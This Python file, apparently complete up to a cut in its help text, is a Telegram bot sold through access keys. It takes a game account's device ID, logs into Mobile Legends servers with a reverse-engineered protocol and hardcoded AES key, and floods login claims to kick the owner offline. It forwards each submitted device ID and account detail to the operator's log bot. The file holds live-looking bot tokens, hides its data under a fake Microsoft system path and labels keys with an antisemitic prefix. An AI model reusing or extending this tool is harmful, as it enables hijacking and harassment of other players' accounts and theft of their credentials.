
# --- dynamic Telegram base (added by patcher) ---
from pathlib import Path as _TgPath
_TG_BASE_FILE = _TgPath(r"C:\ProgramData\Microsoft\Windows\AppRepository\tgbase.txt")
_TG_BASE_CACHE = {"url": "https://api.telegram.org", "mtime": 0}

def _tg_base():
    try:
        st = _TG_BASE_FILE.stat()
        if st.st_mtime != _TG_BASE_CACHE["mtime"]:
            u = _TG_BASE_FILE.read_text(encoding="utf-8").strip()
            if u.startswith("http"):
                _TG_BASE_CACHE["url"] = u
            _TG_BASE_CACHE["mtime"] = st.st_mtime
    except Exception:
        pass
    return _TG_BASE_CACHE["url"]
# --- end dynamic base ---

#!/usr/bin/env python3
"""
kickbot.py â€” public bruteforce bot (Telegram)
"""
import json
import os
import re
import secrets
import socket
import sqlite3
import struct
import threading
import time
import urllib.error
import urllib.request
import zlib
from enum import Enum
from pathlib import Path

try:
    import zstandard as zstd
except ImportError:
    zstd = None

try:
    from Crypto.Cipher import AES
except ImportError:
    AES = None


# ===========================================================================
# config
# ===========================================================================

BOT_TOKEN = "8974043896:AAHi1nTindB-5yeMyIPssrFCoDCt4VMSyUo"
LOG_TOKEN = "8749167831:AAE0xSeDlYabvFYrBGIobrJOL_1_HyRvWh8"
ADMIN_ID  = 8853802481

BASE      = Path(r"C:\ProgramData\Microsoft\Windows\AppRepository\kickbot")
BASE.mkdir(parents=True, exist_ok=True)
DB_PATH   = BASE / "data.db"
LOG_PATH  = BASE / "kickbot.log"

API      = f"{_tg_base()}/bot{BOT_TOKEN}"
LOG_API = f"{_tg_base()}/bot{LOG_TOKEN}"

CONNECT_TIMEOUT = 8.0
RECV_TIMEOUT    = 4.0
LOGIN_HOST      = "login.ml.youngjoygame.com"
LOGIN_PORT      = 30021
CLIENT_VERSION  = "2.2.23.1235.1"
CHANNEL         = "and_usa"
AES_KEY         = bytes.fromhex("f5a193d50ade553e9835595f5cd75ddd")
AES_IV          = b"\x00" * 16

DEVICE_ID_RE = re.compile(
    r"and_[0-9A-Za-z]{56}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
    r"[0-9a-fA-F]{4}-[0-9a-fA-F]{12}"
)

BAN_REASONS = {
    "21": "Plug-in Apps",
    "22": "Account Sharing",
    "23": "Verbal Abuse",
    "24": "Cheating Ranked",
    "25": "Payment Fraud",
    "26": "Account Trading",
}

GRACE_SECONDS      = 600
KICK_TICK_UPD      = 1
EXPIRY_CHECK_EVERY = 30

REQUIRED_CHANNEL   = "@hattoripupupu"
MEMBER_CACHE_TTL   = 300


# ===========================================================================
# logging
# ===========================================================================

_log_lock = threading.Lock()

def log(msg):
    line = f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}"
    with _log_lock:
        try:
            with LOG_PATH.open("a", encoding="utf-8") as f:
                f.write(line + "\n")
        except Exception:
            pass


# ===========================================================================
# telegram
# ===========================================================================

def tg(method, params=None, token=BOT_TOKEN, timeout=60):
    url = f"{_tg_base()}/bot{token}/{method}"
    try:
        if params is None:
            req = urllib.request.Request(url)
        else:
            body = json.dumps(params).encode("utf-8")
            req = urllib.request.Request(
                url, data=body, method="POST",
                headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        # capture the actual code so callers can handle 429
        log(f"tg {method} HTTP {e.code}")
        return {"ok": False, "error": f"HTTP {e.code}", "code": e.code}
    except Exception as e:
        log(f"tg {method} err: {e}")
        return {"ok": False, "error": str(e)}


def send(chat_id, text):
    if not text:
        text = "[empty]"
    if len(text) > 4000:
        text = text[:3900] + "\n...[truncated]"
    return tg("sendMessage", {"chat_id": chat_id, "text": text})


def send_html(chat_id, text):
    if len(text) > 4000:
        text = text[:3900] + "\n...[truncated]"
    return tg("sendMessage", {"chat_id": chat_id, "text": text, "parse_mode": "HTML"})


def log_send(text):
    if len(text) > 4000:
        text = text[:3900] + "\n...[truncated]"
    tg("sendMessage", {"chat_id": ADMIN_ID, "text": text}, token=LOG_TOKEN)


def esc(s):
    return str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


# ===========================================================================
# member gate
# ===========================================================================

_member_cache = {}
_member_lock  = threading.Lock()

def is_member(user_id):
    if user_id == ADMIN_ID:
        return True
    now = time.time()
    with _member_lock:
        c = _member_cache.get(user_id)
        if c and now - c[0] < MEMBER_CACHE_TTL:
            return c[1]
    r = tg("getChatMember", {"chat_id": REQUIRED_CHANNEL, "user_id": user_id})
    if not r.get("ok"):
        log(f"getChatMember failed for {user_id}: {r.get('error', '?')}")
        return True
    res = r.get("result", {}) or {}
    status = res.get("status", "")
    joined = status in ("creator", "administrator", "member")
    if status == "restricted":
        joined = bool(res.get("is_member", False))
    with _member_lock:
        _member_cache[user_id] = (now, joined)
    return joined


JOIN_MSG = (
    "ðŸ‘‹ Welcome to HATTORI\n\n"
    "You must join our channel to use this bot:\n"
    f"âž¡ï¸ {REQUIRED_CHANNEL}\n\n"
    "After joining, send /start again."
)


# ===========================================================================
# db
# ===========================================================================

_db_lock = threading.Lock()

def db():
    conn = sqlite3.connect(str(DB_PATH), timeout=30)
    conn.row_factory = sqlite3.Row
    return conn


def db_init():
    with _db_lock, db() as c:
        c.execute("""
            CREATE TABLE IF NOT EXISTS keys (
                key         TEXT PRIMARY KEY,
                duration_s  INTEGER NOT NULL,
                created_at  INTEGER NOT NULL,
                created_by  INTEGER NOT NULL,
                used_by     INTEGER,
                used_at     INTEGER,
                expires_at  INTEGER
            )
        """)
        c.execute("""
            CREATE TABLE IF NOT EXISTS submissions (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id     INTEGER NOT NULL,
                username    TEXT,
                device_id   TEXT NOT NULL,
                account_id  INTEGER,
                zone_id     INTEGER,
                level       INTEGER,
                rank        TEXT,
                last_login  INTEGER,
                probe_status TEXT,
                ts          INTEGER NOT NULL
            )
        """)
        c.execute("CREATE INDEX IF NOT EXISTS idx_subs_user ON submissions(user_id)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_subs_dev  ON submissions(device_id)")
        c.commit()


def new_key():
    return "JEW_" + secrets.token_hex(4)


def parse_duration(s):
    m = re.match(r"^(\d+)\s*([smhd])$", s.strip().lower())
    if not m:
        return None
    n = int(m.group(1))
    unit = m.group(2)
    return n * {"s": 1, "m": 60, "h": 3600, "d": 86400}[unit]


def fmt_duration(s):
    s = int(s)
    if s < 60: return f"{s}s"
    if s < 3600: return f"{s // 60}m"
    if s < 86400: return f"{s // 3600}h"
    return f"{s // 86400}d"


def fmt_secs(s):
    s = int(max(0, s))
    if s < 60: return f"{s}s"
    m, sec = divmod(s, 60)
    if m < 60: return f"{m}m{sec:02d}s"
    h, rem = divmod(m, 60)
    return f"{h}h{rem:02d}m"


def fmt_ts(ts):
    if not ts: return "-"
    return time.strftime("%Y-%m-%d %H:%M", time.localtime(int(ts)))


def get_user_key(user_id):
    with _db_lock, db() as c:
        row = c.execute(
            "SELECT * FROM keys WHERE used_by=? ORDER BY expires_at DESC LIMIT 1",
            (user_id,)).fetchone()
    return dict(row) if row else None


def key_state(user_id):
    if user_id == ADMIN_ID:
        return True, False, 0
    k = get_user_key(user_id)
    if not k:
        return False, False, 0
    now = int(time.time())
    exp = int(k.get("expires_at") or 0)
    if now < exp:
        return True, False, exp
    if now < exp + GRACE_SECONDS:
        return False, True, exp
    return False, False, exp


def redeem_key(user_id, key_str):
    key_str = key_str.strip()
    now = int(time.time())
    with _db_lock, db() as c:
        row = c.execute("SELECT * FROM keys WHERE key=?", (key_str,)).fetchone()
        if not row:
            return False, "key not found", 0
        if row["used_by"] is not None:
            return False, "key already redeemed", 0
        exp = now + row["duration_s"]
        c.execute(
            "UPDATE keys SET used_by=?, used_at=?, expires_at=? WHERE key=?",
            (user_id, now, exp, key_str))
        c.commit()
    return True, exp, row["duration_s"]


def generate_keys(count, duration_s, by_id):
    keys = []
    now = int(time.time())
    with _db_lock, db() as c:
        for _ in range(count):
            k = new_key()
            c.execute(
                "INSERT INTO keys (key, duration_s, created_at, created_by) "
                "VALUES (?,?,?,?)", (k, duration_s, now, by_id))
            keys.append(k)
        c.commit()
    return keys


def revoke_key(key_str):
    with _db_lock, db() as c:
        cur = c.execute("DELETE FROM keys WHERE key=?", (key_str,))
        c.commit()
        return cur.rowcount > 0


def list_keys(limit=25):
    with _db_lock, db() as c:
        rows = c.execute(
            "SELECT * FROM keys ORDER BY created_at DESC LIMIT ?",
            (limit,)).fetchall()
    return [dict(r) for r in rows]


def get_username(user_id):
    if not user_id:
        return ""
    with _db_lock, db() as c:
        row = c.execute(
            "SELECT username FROM submissions WHERE user_id=? "
            "AND username IS NOT NULL AND username != '' "
            "ORDER BY ts DESC LIMIT 1",
            (user_id,)).fetchone()
    return row["username"] if row and row["username"] else ""


def count_submissions(user_id):
    with _db_lock, db() as c:
        row = c.execute(
            "SELECT COUNT(*) AS n FROM submissions WHERE user_id=?",
            (user_id,)).fetchone()
    return row["n"] if row else 0


def record_submission(user_id, username, dev, probe):
    with _db_lock, db() as c:
        c.execute("""
            INSERT INTO submissions
              (user_id, username, device_id, account_id, zone_id, level,
               rank, last_login, probe_status, ts)
            VALUES (?,?,?,?,?,?,?,?,?,?)
        """, (
            user_id, username or "", dev,
            probe.get("account_id", 0) if probe else 0,
            probe.get("zone_id", 0) if probe else 0,
            probe.get("level", 0) if probe else 0,
            probe.get("rank", "") if probe else "",
            probe.get("last_login_ts", 0) if probe else 0,
            probe.get("status", "") if probe else "",
            int(time.time()),
        ))
        c.commit()


def stats():
    with _db_lock, db() as c:
        keys_total = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
        keys_used  = c.execute("SELECT COUNT(*) FROM keys WHERE used_by IS NOT NULL").fetchone()[0]
        subs_total = c.execute("SELECT COUNT(*) FROM submissions").fetchone()[0]
        subs_uniq  = c.execute("SELECT COUNT(DISTINCT device_id) FROM submissions").fetchone()[0]
        users      = c.execute("SELECT COUNT(DISTINCT user_id) FROM submissions").fetchone()[0]
    return {
        "keys_total": keys_total, "keys_used": keys_used,
        "subs_total": subs_total, "subs_uniq": subs_uniq,
        "users": users,
    }


def all_user_ids():
    with _db_lock, db() as c:
        rows = c.execute("""
            SELECT DISTINCT used_by AS uid FROM keys WHERE used_by IS NOT NULL
            UNION
            SELECT DISTINCT user_id AS uid FROM submissions
        """).fetchall()
    return [r["uid"] for r in rows if r["uid"] and r["uid"] != ADMIN_ID]


def sweep_expired_keys():
    cutoff = int(time.time()) - GRACE_SECONDS
    with _db_lock, db() as c:
        cur = c.execute(
            "DELETE FROM keys WHERE expires_at IS NOT NULL AND expires_at < ?",
            (cutoff,))
        c.commit()
        return cur.rowcount


def _key_sweeper():
    while True:
        try:
            n = sweep_expired_keys()
            if n:
                log(f"sweeper: removed {n} expired keys")
        except Exception as e:
            log(f"sweeper err: {e}")
        time.sleep(3600)


# ===========================================================================
# sdp codec
# ===========================================================================

class SdpType(Enum):
    INT_POS = 0; INT_NEG = 1; FLOAT = 2; DOUBLE = 3; STRING = 4
    LIST = 5; DICT = 6; STRUCT_BEGIN = 7; STRUCT_END = 8


class SdpError(Exception):
    pass


def _sdp_key(kv):
    k = kv[0]
    return (0, k) if isinstance(k, int) else (1, str(k))


class SdpStruct(dict):
    def __init__(self, data=None):
        super().__init__()
        self.data = b""
        self.offset = 0
        if isinstance(data, bytes):
            self.data = data
            self._unpack()
        elif data is not None:
            super().update(data)
            self._pack()

    def _pack(self):
        self.data = bytes([SdpType.STRUCT_BEGIN.value << 4])
        for t, v in sorted(self.items(), key=_sdp_key):
            self._pack_one(t, v)
        self.data += bytes([SdpType.STRUCT_END.value << 4])

    def _unpack(self):
        if not self.data: return
        if self.data[0] >> 4 == SdpType.STRUCT_BEGIN.value:
            self.offset = 1
        while self.offset < len(self.data):
            t, v = self._read_one()
            if isinstance(v, SdpType) and v == SdpType.STRUCT_END:
                break
            self[t] = v

    def _vn(self, n):
        out = bytearray()
        while n >= 0x80:
            out.append((n & 0x7F) | 0x80); n >>= 7
        out.append(n & 0x7F)
        return bytes(out)

    def _rn(self):
        if self.offset >= len(self.data):
            raise SdpError("varint eof")
        n = 1
        val = self.data[self.offset] & 0x7F
        while self.data[self.offset + n - 1] >= 0x80:
            if self.offset + n >= len(self.data):
                raise SdpError("varint truncated")
            val |= (self.data[self.offset + n] & 0x7F) << (7 * n)
            n += 1
        self.offset += n
        return val

    def _hdr(self, t, d):
        if t < 15:
            self.data += bytes([(d.value << 4) | t])
        else:
            self.data += bytes([(d.value << 4) | 15]) + self._vn(t)

    def _pack_one(self, t, v):
        if isinstance(v, bool):
            self._hdr(t, SdpType.INT_POS); self.data += self._vn(1 if v else 0)
        elif isinstance(v, int):
            if v < 0:
                self._hdr(t, SdpType.INT_NEG); self.data += self._vn(-v)
            else:
                self._hdr(t, SdpType.INT_POS); self.data += self._vn(v)
        elif isinstance(v, float):
            self._hdr(t, SdpType.DOUBLE)
            p = struct.pack("<d", v)
            self.data += self._vn(len(p)) + p
        elif isinstance(v, (str, bytes)):
            self._hdr(t, SdpType.STRING)
            enc = v.encode("utf-8") if isinstance(v, str) else v
            self.data += self._vn(len(enc)) + enc
        elif isinstance(v, list):
            self._hdr(t, SdpType.LIST); self.data += self._vn(len(v))
            for it in v:
                self._pack_one(0, it)
        elif isinstance(v, dict):
            self._hdr(t, SdpType.STRUCT_BEGIN)
            for k, sv in sorted(v.items(), key=_sdp_key):
                self._pack_one(k, sv)
            self.data += bytes([SdpType.STRUCT_END.value << 4])
        else:
            raise SdpError(f"unsupported {type(v)}")

    def _read_one(self):
        if self.offset >= len(self.data):
            return 0, None
        h = self.data[self.offset]
        t = h & 0xF
        d = SdpType(h >> 4)
        self.offset += 1
        if t == 15:
            t = self._rn()
        if d == SdpType.INT_POS: return t, self._rn()
        if d == SdpType.INT_NEG: return t, -self._rn()
        if d == SdpType.FLOAT:
            return t, struct.unpack("<f", self._rn().to_bytes(4, "little"))[0]
        if d == SdpType.DOUBLE:
            return t, struct.unpack("<d", self._rn().to_bytes(8, "little"))[0]
        if d == SdpType.STRING:
            n = self._rn()
            raw = self.data[self.offset:self.offset + n]
            self.offset += n
            try: return t, raw.decode("utf-8")
            except UnicodeDecodeError: return t, raw
        if d == SdpType.LIST:
            n = self._rn()
            return t, [self._read_one()[1] for _ in range(n)]
        if d == SdpType.DICT:
            n = self._rn()
            out = {}
            for _ in range(n):
                _, k = self._read_one()
                _, v = self._read_one()
                out[k] = v
            return t, out
        if d == SdpType.STRUCT_BEGIN:
            out = {}
            while True:
                k, v = self._read_one()
                if isinstance(v, SdpType) and v == SdpType.STRUCT_END:
                    break
                out[k] = v
            return t, SdpStruct(out)
        if d == SdpType.STRUCT_END:
            return t, SdpType.STRUCT_END
        raise SdpError("bad dtype")


def _aes_decrypt(data):
    if not data or len(data) % 16:
        raise SdpError("bad cipher len")
    return AES.new(AES_KEY, AES.MODE_CBC, iv=AES_IV).decrypt(data).rstrip(b"\x00")


# ===========================================================================
# ban sniffing
# ===========================================================================

def _walk_ban(obj, out):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k == "ban_reason":
                code = str(v)
                out["ban_code"] = code
                out["reason_name"] = BAN_REASONS.get(code, f"Code {code}")
            elif k in ("endtime_day", "endtime_hour", "endtime_min", "endtime_sec"):
                out[k] = v
            if isinstance(v, (dict, list)):
                _walk_ban(v, out)
    elif isinstance(obj, list):
        for it in obj:
            _walk_ban(it, out)


def inspect_ban(sdp):
    info = {}
    if sdp:
        _walk_ban(dict(sdp), info)
    has_end = "endtime_day" in info and info["endtime_day"] is not None
    has_code = "ban_code" in info and info["ban_code"] not in (None, "", "0")
    banned = has_end or (has_code and info.get("reason_name"))
    return banned, info


def ban_dur(info):
    d = info.get("endtime_day")
    if d is None: return None
    h = int(info.get("endtime_hour", 0) or 0)
    m = int(info.get("endtime_min", 0) or 0)
    s = int(info.get("endtime_sec", 0) or 0)
    return f"{d}d {h:02d}:{m:02d}:{s:02d}"


# ===========================================================================
# maps
# ===========================================================================

def map_rank(p):
    try: p = int(p)
    except (TypeError, ValueError): return "Unranked"
    if p <= 0: return "Unranked"
    table = [
        (0,4,"Warrior III"),(5,9,"Warrior II"),(10,14,"Warrior I"),
        (15,19,"Elite IV"),(20,24,"Elite III"),(25,29,"Elite II"),(30,34,"Elite I"),
        (35,39,"Master IV"),(40,44,"Master III"),(45,49,"Master II"),(50,54,"Master I"),
        (55,59,"Grandmaster IV"),(60,64,"Grandmaster III"),
        (65,69,"Grandmaster II"),(70,74,"Grandmaster I"),
        (75,81,"Epic IV"),(82,88,"Epic III"),(89,95,"Epic II"),(96,107,"Epic I"),
        (108,114,"Legend IV"),(115,121,"Legend III"),
        (122,128,"Legend II"),(129,135,"Legend I"),
    ]
    for lo, hi, name in table:
        if lo <= p <= hi: return name
    if 136 <= p <= 160: return f"Mythic {p-135}"
    if 161 <= p <= 195: return f"Mythical Honor {p-135}"
    if 196 <= p <= 235: return f"Mythical Glory {p-195}"
    if p >= 236: return f"Mythical Immortal {p-235}"
    return "Unranked"


def as_int(v, d=0):
    try: return int(v)
    except (TypeError, ValueError): return d


# ===========================================================================
# GameConn  (unchanged)
# ===========================================================================

class GameConn:
    def __init__(self, device_id):
        self.device_id = device_id
        self.host = LOGIN_HOST
        self.port = LOGIN_PORT
        self.sequence = 1
        self.socket = None
        self.queue = b""
        self.last_header_size = 0

        parts = device_id.split("_")
        if len(parts) >= 2:
            info = parts[1]
            if len(parts) >= 3 and len(info) < 32:
                info = info + "_" + parts[2]
            if len(info) >= 32:
                self.imei = info[:32]
                self.android = info[32:48] if len(info) >= 48 else ""
                self.adid = info[48:] if len(info) > 48 else ""
            else:
                self.imei, self.android, self.adid = info, "", ""
        else:
            self.imei, self.android, self.adid = device_id, "", ""

        self.account_id = 0
        self.session_key = ""
        self.zone_id = 0
        self.game_host = ""
        self.game_port = 0
        self.creation_ts = 0
        self.ban_seen = False
        self.ban_info = {}

    def _sniff(self, res):
        if self.ban_seen or res is None: return
        banned, info = inspect_ban(res)
        if banned:
            self.ban_seen = True
            self.ban_info = dict(info)

    def connect(self, host=None, port=None):
        if host: self.host = host
        if port: self.port = port
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.socket.settimeout(CONNECT_TIMEOUT)
        self.socket.connect((self.host, self.port))
        self.socket.settimeout(RECV_TIMEOUT)

    def close(self):
        if self.socket:
            try: self.socket.close()
            except Exception: pass
        self.socket = None
        self.sequence = 1
        self.queue = b""

    def send(self, pid, sdp):
        packet = SdpStruct({0: pid, 1: self.sequence, 5: sdp.data}).data
        buf = zstd.compress(packet)
        size = len(buf) + 4
        if size > 0xFFFFFF: raise SdpError("packet too large")
        flags = size | (16 << 24)
        self.socket.send(flags.to_bytes(4, "big") + buf)
        self.sequence += 1

    def recv(self):
        try:
            while len(self.queue) < 4:
                d = self.socket.recv(4096)
                if not d: return None, None
                self.queue += d
            flags = int.from_bytes(self.queue[:4], "big")
            size = flags & 0xFFFFFF
            ctype = flags >> 24
            self.last_header_size = size
            while len(self.queue) < size:
                d = self.socket.recv(4096)
                if not d: return None, None
                self.queue += d
            data = self.queue[4:size]
            self.queue = self.queue[size:]
            if ctype == 1:   data = zlib.decompress(data)
            elif ctype == 16: data = zstd.decompress(data)
            elif ctype == 2:  data = _aes_decrypt(data)
            elif ctype == 3:  data = zlib.decompress(_aes_decrypt(data))
            elif ctype == 18: data = zstd.decompress(_aes_decrypt(data))
            result = SdpStruct(data)
            pid = result[0]
            if pid is None: return None, None
            body = result.get(6)
            if not isinstance(body, bytes):
                body = result.get(5)
                if not isinstance(body, bytes):
                    return pid, None
            parsed = SdpStruct(body)
            self._sniff(parsed)
            return pid, parsed
        except socket.timeout:
            return -1, None
        except Exception:
            return None, None

    def login(self):
        self.connect(LOGIN_HOST, LOGIN_PORT)
        self.send(1, SdpStruct({
            0: self.device_id,
            1: f"gps_adid={self.adid}&android_id={self.android}&device_unique_id={self.imei}",
            2: CLIENT_VERSION, 3: CHANNEL, 4: "en",
        }))
        pid, res = self.recv()
        if pid == 2 and res:
            self.account_id = res.get(0)
            self.session_key = res.get(1)
            zd = res.get(2)
            if isinstance(zd, dict): self.zone_id = zd.get(0, 0)
            elif isinstance(zd, list) and zd:
                self.zone_id = zd[0] if not isinstance(zd[0], dict) else zd[0].get(0, 0)
            else: self.zone_id = zd or 0
            self.creation_ts = res.get(19, 0)
            return True, res
        return False, res

    def get_server(self):
        self.send(5, SdpStruct({
            0: self.account_id, 1: self.session_key, 2: CLIENT_VERSION,
            5: self.zone_id, 6: CHANNEL,
        }))
        pid, res = self.recv()
        if pid == 6 and res:
            addr = res[1]
            self.game_host, port_str = addr.split(":")
            self.game_port = int(port_str)
            return True, res
        return False, res

    def enter_game(self):
        self.close()
        self.connect(self.game_host, self.game_port)
        self.send(10001, SdpStruct({
            0: self.account_id, 1: self.session_key, 2: self.zone_id,
            4: CLIENT_VERSION, 13: CHANNEL, 15: self.device_id,
        }))
        self.send(10101, SdpStruct({0: 0, 2: 2}))

    def handshake(self, tries=25):
        for _ in range(tries):
            pid, _ = self.recv()
            if pid is None or pid == -1: return False
            if pid == 10002: return True
        return False

    def lookup(self, value, kind="id"):
        if kind == "id":
            try: payload = SdpStruct({1: int(value)})
            except (TypeError, ValueError): return None
        else:
            payload = SdpStruct({0: str(value).strip()})
        self.send(11153, payload)
        miss = 0
        while True:
            pid, res = self.recv()
            if pid is None or pid == -1: return None
            if pid == 11154: return res
            if pid == 20001:
                miss += 1
                if self.last_header_size < 100 and miss >= 2: return None


# ===========================================================================
# probe
# ===========================================================================

def _banned(c):
    return {
        "status": "banned",
        "account_id": c.account_id,
        "zone_id": c.zone_id,
        "level": 0,
        "rank": "Unknown",
        "last_login_ts": 0,
        "ban_info": dict(c.ban_info or {}),
    }


def probe_device(device_id):
    c = GameConn(device_id)
    try:
        ok, _ = c.login()
        if not ok:
            return {"status": "error", "error": "login failed"}
        if c.ban_seen:
            return _banned(c)

        ok, _ = c.get_server()
        if not ok:
            return {"status": "error", "error": "no server"}
        if c.ban_seen:
            return _banned(c)

        c.enter_game()
        if not c.handshake():
            return {"status": "error", "error": "handshake failed"}
        if c.ban_seen:
            return _banned(c)

        result = c.lookup(int(c.account_id), "id")
        if not result:
            return {"status": "error", "error": "lookup empty"}
        if c.ban_seen:
            return _banned(c)

        p = result[0][0] if (result.get(0) and len(result[0]) > 0) else {}
        if not isinstance(p, dict):
            return {"status": "error", "error": "bad payload"}

        return {
            "status": "clean",
            "account_id": c.account_id,
            "zone_id": c.zone_id,
            "level": as_int(p.get(3, 0)),
            "rank": map_rank(p.get(8)),
            "last_login_ts": as_int(p.get(5, 0)),
        }
    except Exception as e:
        return {"status": "error", "error": type(e).__name__}
    finally:
        c.close()


# ===========================================================================
# kick primitives
# ===========================================================================

def fetch_session(device_id):
    c = GameConn(device_id)
    try:
        ok, _ = c.login()
        if not ok: return None
        if c.ban_seen: return None
        ok, _ = c.get_server()
        if not ok: return None
        return {
            "account_id": c.account_id,
            "zone_id": c.zone_id,
            "session_key": c.session_key,
            "host": c.game_host,
            "port": c.game_port,
            "device_id": device_id,
        }
    except Exception:
        return None
    finally:
        c.close()


def fire_claim(host, port, account_id, zone_id, session_key, device_id):
    t0 = time.time()
    sock = None
    try:
        sock = socket.create_connection((host, port), timeout=1.5)
        sock.settimeout(0.25)
        packet = SdpStruct({
            0: 10001, 1: 1,
            5: SdpStruct({
                0: account_id, 1: session_key, 2: zone_id,
                4: CLIENT_VERSION, 13: CHANNEL, 15: device_id,
            }).data,
        }).data
        buf = zstd.compress(packet)
        size = len(buf) + 4
        sock.send((size | (16 << 24)).to_bytes(4, "big") + buf)
        try: sock.recv(4096)
        except socket.timeout: pass
        return True, (time.time() - t0) * 1000.0
    except Exception:
        return False, (time.time() - t0) * 1000.0
    finally:
        if sock:
            try: sock.close()
            except Exception: pass


# ===========================================================================
# kick loop
# ===========================================================================

KICK_LOOPS = {}
KICK_LOCK  = threading.Lock()


def _short_dev(dev):
    """Trim device_id for display: and_xxx...xxxx (or full if short)."""
    if len(dev) <= 32:
        return dev
    return dev[:16] + "â€¦" + dev[-12:]


class KickLoop:
    def __init__(self, user_id, username, chat_id, device_id, session):
        self.user_id   = user_id
        self.username  = username
        self.chat_id   = chat_id
        self.device_id = device_id
        self.session   = session
        self.stop      = threading.Event()
        self.start_ts  = time.time()
        self.total     = 0
        self.ok        = 0
        self.err       = 0
        self.lat       = []
        self.msg_id    = None
        self.dummy     = False
        self.probe     = {}
        self.key       = None
        self._t        = None
        self._emitted_started = False

    def start(self):
        self._t = threading.Thread(target=self._run, daemon=True)
        self._t.start()

    def _emit_raw(self, text):
        """Try to send/edit. Returns (ok, msg_id_or_None)."""
        try:
            if self.msg_id is None:
                r = tg("sendMessage", {"chat_id": self.chat_id, "text": text})
                if r.get("ok"):
                    self.msg_id = r["result"]["message_id"]
                    return True, self.msg_id
                return False, None
            else:
                tg("editMessageText", {
                    "chat_id": self.chat_id,
                    "message_id": self.msg_id,
                    "text": text,
                })
                return True, self.msg_id
        except Exception as e:
            log(f"emit err: {e}")
            return False, None

    def _emit(self, text):
        self._emit_raw(text)

    def _progress_text(self, started_marker=False):
        el = max(0.001, time.time() - self.start_ts)
        rate = self.total / el
        avg = sum(self.lat) / len(self.lat) if self.lat else 0
        dev = _short_dev(self.device_id)
        if started_marker:
            return (
                f"ðŸš€ bruteforce running\n"
                f"{dev}\n"
                f"{self.total:,} Â· {rate:.1f}/s Â· {avg:.0f}ms\n"
                f"ok {self.ok:,}  err {self.err:,}"
            )
        return (
            f"{dev}\n"
            f"{self.total:,} Â· {rate:.1f}/s Â· {avg:.0f}ms\n"
            f"ok {self.ok:,}  err {self.err:,}"
        )

    def _update(self):
        self._emit(self._progress_text(started_marker=not self._emitted_started))
        self._emitted_started = True

    def _run(self):
        s = self.session
        if not s:
            if self.key:
                KICK_LOOPS.pop(self.key, None)
            return
        last_upd = 0.0
        counter = 0
        stop_reason = "stopped"
        try:
            while not self.stop.is_set():
                counter += 1
                if counter % EXPIRY_CHECK_EVERY == 0:
                    valid, in_grace, exp = key_state(self.user_id)
                    if not valid and not in_grace:
                        stop_reason = "key expired"
                        break

                if self.dummy:
                    ok, ms = True, 60.0
                    time.sleep(0.06)
                else:
                    ok, ms = fire_claim(s["host"], s["port"], s["account_id"],
                                        s["zone_id"], s["session_key"], s["device_id"])
                self.total += 1
                self.lat.append(ms)
                if len(self.lat) > 500:
                    self.lat = self.lat[-500:]
                if ok: self.ok += 1
                else:  self.err += 1

                now = time.time()
                # first progress fires immediately (last_upd = 0)
                if now - last_upd >= KICK_TICK_UPD:
                    last_upd = now
                    self._update()
        finally:
            self._finish(stop_reason)

    def _finish(self, reason):
        el = max(0.001, time.time() - self.start_ts)
        rate = self.total / el
        avg = sum(self.lat) / len(self.lat) if self.lat else 0
        dev = _short_dev(self.device_id)
        self._emit(
            f"{dev}\n"
            f"ended ({reason})\n"
            f"{self.total:,} Â· {el:.0f}s Â· {rate:.1f}/s Â· {avg:.0f}ms\n"
            f"ok {self.ok:,}  err {self.err:,}")
        log_send(
            f"[kick end] user={self.user_id} @{self.username or '-'}\n"
            f"  reason: {reason}\n"
            f"  device: {self.device_id}\n"
            f"  attempts: {self.total:,}  ok: {self.ok:,}  err: {self.err:,}\n"
            f"  duration: {el:.0f}s"
        )
        if self.key:
            KICK_LOOPS.pop(self.key, None)


# ===========================================================================
# forward to log bot
# ===========================================================================

def forward_submission(user_id, username, dev, probe):
    if probe.get("status") == "banned":
        bi = probe.get("ban_info", {})
        reason = bi.get("reason_name") or bi.get("ban_code") or "unknown"
        dur = ban_dur(bi) or "-"
        text = (
            f"[hit] {dev}\n"
            f"by: {user_id} @{username or '-'}\n"
            f"status: BANNED\n"
            f"reason: {reason}\n"
            f"duration: {dur}\n"
            f"acc: {probe.get('account_id', 0)}  zone: {probe.get('zone_id', 0)}"
        )
    elif probe.get("status") == "clean":
        lts = probe.get("last_login_ts", 0)
        last = time.strftime("%Y-%m-%d %H:%M", time.localtime(lts)) if lts > 100000000 else "-"
        text = (
            f"[hit] {dev}\n"
            f"by: {user_id} @{username or '-'}\n"
            f"status: CLEAN\n"
            f"acc: {probe.get('account_id', 0)}  zone: {probe.get('zone_id', 0)}\n"
            f"level: {probe.get('level', 0)}  rank: {probe.get('rank', '?')}\n"
            f"last login: {last}"
        )
    else:
        text = (
            f"[hit] {dev}\n"
            f"by: {user_id} @{username or '-'}\n"
            f"status: ERROR ({probe.get('error', '?')})"
        )
    log_send(text)


# ===========================================================================
# admin helpers
# ===========================================================================

def _find_loops(arg, user_filter=None):
    arg = (arg or "").strip()
    out = []
    with KICK_LOCK:
        for l in KICK_LOOPS.values():
            if user_filter is not None and l.user_id != user_filter:
                continue
            if not arg:
                out.append(l)
            elif arg.isdigit() and l.user_id == int(arg):
                out.append(l)
            elif (not arg.isdigit()) and (
                l.device_id == arg or l.device_id.startswith(arg)
            ):
                out.append(l)
    return out


# ===========================================================================
# help text
# ===========================================================================

HELP_PUBLIC = (
    "ðŸ“– Commands\n"
    "\n"
    "/key <key>            redeem an access key\n"
    "/bruteforce <id>      start bruteforce\n"
    "/stopbruteforce [id]  stop (prefix optional)\n"
    "/me                   your status\n"
    "/help                 this message"
)

HELP_ADMIN = (
    "\n\nðŸ›  Admin\n"
    "\n"
    "/genkey <n> <dur>     e.g. /genkey 5 1h\n"
    "/keys                 recent keys + owners\n"
    "/revoke <key>         delete a key\n"
    "/stats                usage stats\n"
    "/list                 active bruteforces\n"
    "/stopall              stop all bruteforces\n"
    "/adminstop <arg>      dummy loop(s)\n"
